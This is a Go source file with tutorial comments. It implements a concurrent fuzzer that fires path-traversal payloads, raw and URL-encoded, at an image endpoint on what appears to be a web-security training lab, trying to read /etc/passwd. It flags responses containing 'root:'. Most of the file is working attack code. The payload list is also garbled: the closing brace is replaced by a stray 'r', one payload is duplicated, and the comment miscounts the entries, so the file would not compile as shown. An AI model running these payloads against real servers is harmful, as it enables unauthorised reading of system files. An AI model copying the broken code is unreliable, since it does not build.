// This program demonstrates a very small HTTP fuzzer that tries common
// path-traversal payloads against a target endpoint. The goal is to help new
// Go developers understand every moving part, so the comments explain both the
// Go syntax and the overall idea.
// - Build and run with: go build fuzzer.go && ./fuzzer
// - The code is intentionally small so the explanations can stay close to the logic.
// -------------------------------------------------------------------------------
// PACKAGE DECLARATION
// Every Go file starts by declaring which package it belongs to. The special
// package name `main` tells the compiler this file should build into an
// executable program with a `main()` entry point.
package main

// IMPORT BLOCK
// The import block pulls in other packages (modules) from the Go standard
// library so we can reuse their types and functions.
//   - "fmt" provides formatted I/O helpers like `fmt.Println`.
//   - "io/ioutil" lets us read an entire HTTP response body easily.
//   - "net/http" contains the HTTP client we need to send requests.
//   - "sync" gives us concurrency primitives such as `WaitGroup`.
//   - "time" provides the duration type we use for a request timeout.
// The parentheses allow multiple packages to be listed in a clean block.
import (
	"fmt"
	"io/ioutil"
	"net/http"
	"sync"
	"time"
)

// GLOBAL VARIABLES
// `var target = ...` declares a package-level variable that holds the base URL
// we want to fuzz. Go uses the keyword `var` for variable declarations.
// Strings are double-quoted sequences of characters. We include the query
// parameter (`?filename=`) so we can append payloads later.
var host = "https://0ac3000304a782ac80b4801b001600d4.web-security-academy.net"
var target = host + "/image?filename="

// `payloads` is a slice of strings. Slices are Go's dynamic arrays. The literal
// `[]string{ ... }` creates a new slice and populates it with four payloads that
// try to escape out of the expected directory on a server.
//   - The first entry uses raw `../` traversal.
//   - The second entry uses nested traversal.
//   - The third entries are URL-encoded variants (one level).
//   - The fourth entries are URL-encoded variants (two levels).
//   - The last entry is a direct reference to `/etc/passwd`.
//
// In Go, trailing commas inside composite literals are required when the literal
// spans multiple lines.
var payloads = []string{
	"../../../etc/passwd",
	"....//....//....//etc/passwd",
  "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
	"%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
	"%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
	"/etc/passwd",
r


// `func main()`. No arguments, no return value.
func main() {
	// The `http.Client` type manages HTTP requests. Here we create one with a
	// pointer literal `&http.Client{...}` so we can set fields during creation.
	// Inside the braces we give it a 10 second timeout using the `time.Second`
	// constant multiplied by the integer 10.
	client := &http.Client{Timeout: 10 * time.Second}

	// `sync.WaitGroup` lets us wait for multiple goroutines to finish. We declare
	// a variable `wg` with type `sync.WaitGroup`. The zero value is ready to use.
	var wg sync.WaitGroup

	// The `make` function creates slices, maps, and channels that need memory
	// allocation. Here we make a channel that carries empty structs (`struct{}`)
	// and has capacity 200. Sending to this buffered channel works like a
	// semaphore: it lets at most 200 concurrent goroutines run.
	sem := make(chan struct{}, 200) // concurrency

	// RANGE LOOP
	// `for _, p := range payloads` loops over every entry of `payloads`.
	// The blank identifier `_` skips the index, keeping only the payload value.
	for _, p := range payloads {
		// We tell the wait group we are starting one more goroutine by calling
		// `Add(1)` before launching it.
		wg.Add(1)

		// Sending an empty struct into the semaphore channel reserves one slot.
		// If the buffer is full, this send blocks until another goroutine finishes.
		sem <- struct{}{}

		// Anonymous Goroutine
		// `go func(payload string){ ... }(p)` spins up a new goroutine (lightweight
		// thread). The literal `func(payload string){...}` is an anonymous function
		// that takes one parameter. The `(p)` at the end immediately passes the
		// current payload value to the goroutine. This avoids a classic closure bug
		// where every goroutine shares the same loop variable.
		go func(payload string) {
			// `defer` schedules a function to run when the surrounding function
			// returns. We use two defers here so they run in reverse order:
			//   1. `wg.Done()` signals the wait group that this goroutine has finished.
			//   2. `<-sem` releases the semaphore slot so another goroutine can start.
			defer wg.Done()
			defer func() { <-sem }()

			// Build the final URL by concatenating the target prefix with the payload.
			// We avoid calling `url.QueryEscape` so already-encoded payloads are sent
			// exactly as defined above.
			u := target + payload

			// Send the HTTP GET request. `client.Get` returns a response and an error.
			// In Go, it is idiomatic to check errors immediately.
			resp, err := client.Get(u)
			if err != nil {
				// `fmt.Println` prints arguments separated by spaces and ends with a newline.
				fmt.Println("ERR", payload, err)
				return
			}

			// Body reading
			// `ioutil.ReadAll` reads the entire response body into memory. We ignore
			// the returned error for brevity (`_`). Afterwards we close the body to
			// free the network resources.
			body, _ := ioutil.ReadAll(resp.Body)
			resp.Body.Close()

			// Print the HTTP status code, which payload was used, and how many bytes
			// came back. `fmt.Printf` allows C-style format strings.
			fmt.Printf("[%d] %s -> %d bytes\n", resp.StatusCode, payload, len(body))

			// Heuristic: flag payloads whose responses look promising. We check for
			// unusually large bodies or known strings from `/etc/passwd`.
			if len(body) > 2000 || containsHint(body) {
				fmt.Println("POTENTIAL:", payload)
			}
		}(p)
	}

	// Wait for every goroutine to call `wg.Done()`. Without this, the program
	// could exit before workers finish.
	wg.Wait()
}

// containsHint looks for simple signs that the response might contain sensitive
// data. The parameter type is `[]byte`, which is how Go represents binary data.
// We convert it to a string so we can perform substring checks.
func containsHint(b []byte) bool {
	s := string(b)
	return (len(s) > 0 && (contains(s, "root:") || contains(s, "UID=")))
}

// contains is a helper that wraps our manual substring search. Returning
// `bool` communicates the result clearly.
func contains(s, sub string) bool { return len(s) >= len(sub) && (stringIndex(s, sub) >= 0) }

// naive index to avoid imports in example (replace with strings.Contains)
// stringIndex walks through the string one rune at a time and compares slices.
// It returns the index of the first match or -1 if the substring is missing.
func stringIndex(s, sub string) int {
	for i := 0; i+len(sub) <= len(s); i++ {
		if s[i:i+len(sub)] == sub {
			return i
		}
	}
	return -1
}
